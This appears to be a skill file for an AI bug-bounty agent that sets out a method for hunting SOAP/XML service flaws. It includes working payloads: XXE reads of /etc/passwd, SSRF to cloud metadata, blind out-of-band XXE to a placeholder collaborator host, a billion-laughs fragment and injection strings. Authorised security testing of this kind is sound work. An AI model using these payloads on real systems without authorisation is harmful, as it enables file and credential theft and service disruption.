---
name: hunt-soap
description: Hunting skill for SOAP/XML web service vulnerabilities. WSDL discovery, XXE, XML bomb, WS-Security bypass, SOAP action spoofing, XML injection, XPath injection.
sources: wstg, owasp
---
> ## READ COMPLETENESS (MANDATORY)
> This file may exceed the ~50 KB reader limit and be shown truncated.
> If the content below stops abruptly (or you cannot see the END-OF-SKILL
> marker at the bottom), continue reading from the cutoff via `offset`/`limit`
> until you reach that marker. Never test/payload/report before you have seen it.


## Crown Jewel Targets

**Highest-paying asset types:**
- **Legacy enterprise SOAP services** (financial, healthcare, government) — WSDL-discovered admin operations with no auth
- **SOAP-to-REST API gateways** — SOAPAction spoofing bypasses REST-level authorization
- **Payment processing SOAP endpoints** — XML injection in financial fields for amount manipulation
- **Internal microservices exposed via SOAP** — XXE in inter-service XML parsing reaches cloud metadata

## Attack Surface Signals

### WSDL Discovery Paths
```
/service?wsdl
/service.asmx?wsdl
/Service.svc?wsdl
/axis2/services/listServices
/cxf/services
/ws/service.wsdl
```

### Response Headers
```
Content-Type: text/xml; charset=utf-8
SOAPAction: "..."
X-Powered-By: Axis2
X-Powered-By: .NET
```

## Step-by-Step Hunting Methodology

1. **Discover WSDL.** Probe all known paths. If found, download and enumerate all operations — especially admin, debug, and data-dump operations.
2. **Test SOAPAction spoofing.** Swap the SOAPAction header value while keeping the body the same. Send empty SOAPAction, admin SOAPAction, and random SOAPAction values.
3. **Test for XML External Entities (XXE).** Inject DOCTYPE declarations with external entities for file read, SSRF, and blind OOB exfiltration.
4. **Test XML bomb (entity expansion DoS).** Minimal billion-laughs variant — test parser limits.
5. **Test XML injection.** Inject extra XML elements into parameter values to manipulate queries.
6. **Test XPath injection.** Submit XPath metacharacters (`' OR '1'='1`) in string parameters.
7. **Test WS-Security.** Send requests with missing security headers, expired timestamps, modified usernames.
8. **Test SQL injection through SOAP params.** Submit SQLi payloads in all string parameters.
9. **Test for verbose fault messages.** Send malformed XML to trigger stack traces and internal path disclosure.

## Payload & Detection Patterns

### XXE File Read
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<soap:Envelope xmlns:soap="..."><soap:Body><GetUser><userId>&xxe;</userId></GetUser></soap:Body></soap:Envelope>
```

### XXE SSRF (Cloud Metadata)
```xml
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]>
```

### Blind XXE OOB
```xml
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://YOUR.burpcollaborator.net/xxe.dtd">%xxe;]>
```

### SOAPAction Spoofing
```
SOAPAction: ""                           — empty
SOAPAction: "http://target/AdminOp"      — admin
SOAPAction: "anything"                    — random
```

### XML Bomb (limited)
```xml
<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;">
```

## Detection Criteria

- WSDL accessible without auth → Medium
- XXE file read confirmed → High
- SOAPAction spoofing bypasses auth → High
- Verbose SOAP faults reveal internals → Low
- XML bomb causes latency → Medium

## Common Root Causes
1. WSDL left enabled in production
2. SOAPAction routing checked before auth
3. XML parser has external entities enabled (default in older Java/.NET)
4. Entity expansion limits not configured
5. SOAP fault messages include full stack traces

---

<!-- END-OF-SKILL v1.0 — If you cannot see this marker, you did NOT read the full file. Continue reading (offset/limit) until you reach it before any testing. -->


